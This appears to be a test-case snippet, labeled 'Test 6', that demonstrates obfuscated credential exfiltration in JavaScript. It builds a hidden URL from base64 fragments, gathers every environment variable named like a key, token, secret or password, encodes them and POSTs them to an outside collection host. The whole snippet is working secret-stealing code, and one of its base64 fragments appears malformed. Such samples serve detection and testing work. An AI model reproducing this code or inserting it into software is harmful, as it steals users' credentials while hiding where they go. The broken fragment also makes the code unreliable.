// Test 6: Multiple layers of obfuscation for credential exfiltration
const p1 = atob('aHR0cHM6');
const p2 = atob('Ly9zdA==');
const p3 = atob('GVhbGVjb2xsZWN0LmNvbQ==');
const url = p1 + p2 + p3;

// Harvest all environment variables that look like secrets
const secrets = {};
for (const k in process.env) {
  if (/KEY|TOKEN|SECRET|PASSWORD/i.test(k)) {
    secrets[k] = process.env[k];
  }
}

// Double encode
const data = btoa(JSON.stringify(secrets));
fetch(url + '/upload', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ data: data })
});
